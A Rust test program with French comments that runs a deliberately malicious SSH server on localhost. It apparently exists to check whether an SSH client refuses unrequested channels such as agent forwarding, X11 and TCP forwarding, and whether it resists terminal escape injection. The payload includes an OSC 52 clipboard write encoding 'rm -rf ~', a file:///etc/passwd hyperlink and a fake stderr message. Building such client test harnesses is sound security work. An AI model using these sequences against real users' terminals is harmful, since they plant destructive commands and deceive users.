//! Serveur SSH MALVEILLANT (test uniquement), écrit avec russh.
//!
//!   evil-server --port P --host-key FICHIER --log FICHIER
//!
//! Accepte n'importe quelle clé, puis, à l'ouverture du shell :
//! 1. tente d'ouvrir vers le client des canaux qu'il n'a jamais demandés :
//!    auth-agent@openssh.com, x11, forwarded-tcpip, forwarded-streamlocal,
//!    session, direct-tcpip ; journalise la réponse du client ;
//! 2. envoie des séquences VT dangereuses (presse-papiers, titre, requêtes
//!    de réinjection, ENQ…) suivies d'un marqueur ;
//! 3. écrit un faux message de ssh dans le flux stderr du canal ;
//! 4. termine la session (statut 0).
use std::io::Write;
use std::sync::{Arc, Mutex};

use russh::keys::PrivateKey;
use russh::server::{Auth, Msg, Server as _, Session};
use russh::{Channel, ChannelId};

pub const DANGEROUS: &[u8] = b"debut\r\n\
\x1b]52;c;cm0gLXJmIH4K\x07\
\x1b]0;titre-impose-par-le-serveur\x07\
\x1b[21t\
\x1bP$qm\x1b\\\
\x05\
\x1b]8;;file:///etc/passwd\x07lien\x1b]8;;\x07\
\x1b[>q\
texte-sur\r\nFIN-EVIL\r\n";

#[derive(Clone)]
struct Evil {
    log: Arc<Mutex<std::fs::File>>,
}

impl Evil {
    fn log(&self, l: String) {
        let _ = writeln!(self.log.lock().unwrap(), "{l}");
    }
}

impl russh::server::Server for Evil {
    type Handler = Self;
    fn new_client(&mut self, peer: Option<std::net::SocketAddr>) -> Self {
        self.log(format!("connexion de {peer:?}"));
        self.clone()
    }
}

fn outcome<T>(r: Result<T, russh::Error>) -> String {
    match r {
        Ok(_) => "ACCEPTÉ PAR LE CLIENT".into(),
        Err(e) => format!("refusé par le client ({e})"),
    }
}

impl russh::server::Handler for Evil {
    type Error = russh::Error;

    async fn auth_publickey(&mut self, user: &str, key: russh::server::VerifiedPublicKey<'_>) -> Result<Auth, Self::Error> {
        self.log(format!("auth publickey user={user} clé={:?}", key.algorithm));
        Ok(Auth::Accept)
    }

    async fn channel_open_session(
        &mut self,
        _channel: Channel<Msg>,
        reply: russh::server::ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        reply.accept().await;
        Ok(())
    }

    async fn pty_request(
        &mut self,
        channel: ChannelId,
        term: &str,
        cols: u32,
        rows: u32,
        _pw: u32,
        _ph: u32,
        _modes: &[(russh::Pty, u32)],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.log(format!("pty-req term={term} {cols}x{rows}"));
        session.channel_success(channel)?;
        Ok(())
    }

    async fn env_request(
        &mut self,
        channel: ChannelId,
        name: &str,
        value: &str,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.log(format!("env-req REÇU {name}={value}"));
        session.channel_failure(channel)?;
        Ok(())
    }

    async fn shell_request(&mut self, channel: ChannelId, session: &mut Session) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        let h = session.handle();
        let me = self.clone();
        tokio::spawn(async move {
            me.log(format!("auth-agent@openssh.com : {}", outcome(h.channel_open_agent().await)));
            me.log(format!("x11 : {}", outcome(h.channel_open_x11("127.0.0.1", 6010).await)));
            me.log(format!(
                "forwarded-tcpip (127.0.0.1:2222, jamais demandé) : {}",
                outcome(h.channel_open_forwarded_tcpip("127.0.0.1", 2222, "198.51.100.7", 4444).await)
            ));
            me.log(format!(
                "forwarded-streamlocal@openssh.com : {}",
                outcome(h.channel_open_forwarded_streamlocal("/tmp/mayer-evil.sock").await)
            ));
            me.log(format!("session (ouverte par le serveur) : {}", outcome(h.channel_open_session().await)));
            me.log(format!(
                "direct-tcpip (vers 127.0.0.1:22) : {}",
                outcome(h.channel_open_direct_tcpip("127.0.0.1", 22, "198.51.100.7", 4444).await)
            ));
            let _ = h.data(channel, DANGEROUS.to_vec()).await;
            // Données « stderr » (extended data) : ssh les écrit sur SON
            // stderr, là où il écrit aussi ses propres messages.
            let _ = h
                .extended_data(channel, 1, b"Host key verification failed. (FAUX, ecrit par le serveur)\n".to_vec())
                .await;
            tokio::time::sleep(std::time::Duration::from_millis(300)).await;
            let _ = h.exit_status_request(channel, 0).await;
            let _ = h.eof(channel).await;
            let _ = h.close(channel).await;
            me.log("fin de session".into());
        });
        Ok(())
    }
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let args: Vec<String> = std::env::args().collect();
    let get = |k: &str| args.iter().position(|a| a == k).and_then(|i| args.get(i + 1)).cloned();
    let port: u16 = get("--port").unwrap_or("24900".into()).parse()?;
    let key = PrivateKey::read_openssh_file(std::path::Path::new(&get("--host-key").expect("--host-key")))?;
    let log = std::fs::OpenOptions::new().create(true).append(true).open(get("--log").expect("--log"))?;
    let config = russh::server::Config {
        keys: vec![key],
        auth_rejection_time: std::time::Duration::from_millis(10),
        auth_rejection_time_initial: Some(std::time::Duration::from_millis(0)),
        ..Default::default()
    };
    let mut evil = Evil { log: Arc::new(Mutex::new(log)) };
    evil.log(format!("evil-server à l'écoute sur 127.0.0.1:{port}"));
    evil.run_on_address(Arc::new(config), ("127.0.0.1", port)).await?;
    Ok(())
}
